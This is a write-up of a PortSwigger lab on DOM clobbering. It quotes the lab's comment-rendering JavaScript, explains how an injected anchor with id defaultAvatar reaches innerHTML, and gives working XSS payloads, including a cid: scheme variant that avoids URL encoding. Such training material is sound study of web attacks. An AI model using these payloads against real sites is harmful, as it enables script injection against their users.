---
title: "DOM Clobbering XSS | PortSwigger"
description: >-
  DOM Clobbering XSS notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM Clobbering XSS

### Exploiting DOM Clobbering to Enable XSS

{% embed URL="https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-XSS-exploiting-dom-clobbering" %}

Exploit an DOM-clobbering vulnerability. Comment functionality allows a "safe" HTML. The objective is to inject an HTML fragment that overwrites a DOM variable (clobbering) and to string on an XSS execution (`alert()`).

<figure><img src="../../.gitbook/assets/{3F519A83-B505-47E7-B40E-65B5329AB703}.png" alt=""><figcaption></figcaption></figure>

The comment area accepts HTML and some elements are returned (e.g., a `<h1>` interpreter).

<figure><img src="../../.gitbook/assets/{ADDAA716-64A1-4DD6-AA85-861408CB4162}.png" alt="" width="539"><figcaption></figcaption></figure>

* The client-side script loads and displays the recovered comments in JSON. It uses `DOMPurify.sanitize()` to clean `author` and `body` fields, but other DOM manipulations remain vulnerable to clobbering.

```javascript
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(data) {
        return data.replace(/[<>'"]/g, function(c){
            return '&#' + c.charCodeAt(0) + ';';
        })
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let defaultAvatar = window.defaultAvatar || {avatar: '/resources/images/avatarDefault.svg'}
            let avatarImgHTML = '<img class="avatar" src="' + (comment.avatar ? escapeHTML(comment.avatar) : defaultAvatar.avatar) + '">';

            let divImgContainer = document.createElement("div");
            divImgContainer.innerHTML = avatarImgHTML

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + DOMPurify.sanitize(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(divImgContainer);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = DOMPurify.sanitize(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

* The code creates a `defaultAvatar` object by reading `window.defaultAvatar` if present; `defaultAvatar` can therefore be overwritten via a DOM element with a `defaultAvatar` (clobbering) identifier.
* As the `src` attribute of the `<img>` is built from `defaultAvatar.avatar` when `comment.avatar` is absent, it is possible to force a `defaultAvatar` controlled by the attacker to influence the inserted value.
* The insertion is done by `divImgContainer.innerHTML = avatarImgHTML`, which triggers the interpretation of the built HTML string.

{% code overflow="wrap" %}
```javascript
let avatarImgHTML = '<img class="avatar" src="' + (comment.avatar ? escapeHTML(comment.avatar) : defaultAvatar.avatar) + '">';
```
{% endcode %}

Attempt to force `defaultAvatar` via a `<a id=defaultAvatar>` element containing an attribute likely to cause a client-side error (e.g. `onerror=alert(0)`).

```html
<a id=defaultAvatar>
<a id=defaultAvatar name=avatar href="0&quot;onerror=alert(0)>//">
```

This is  urlencoded  by the system

<figure><img src="../../.gitbook/assets/{EBF4A302-DD1B-4692-A7AB-74D08565C923}.png" alt="" width="480"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{A41A9006-852D-44C9-B580-9445618CA502}.png" alt=""><figcaption></figcaption></figure>

Contouring tested using a `cid:` schema so that the value is not encoded:

```javascript
<a id=defaultAvatar>
<a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(0)>//">
```

the latter is interpreted

<figure><img src="../../.gitbook/assets/{2B4FCA7B-0FE9-4492-AFF0-C926D120517B}.png" alt="" width="443"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{36495909-F4B1-4BEA-992E-A5B8306C556F}.png" alt=""><figcaption></figcaption></figure>
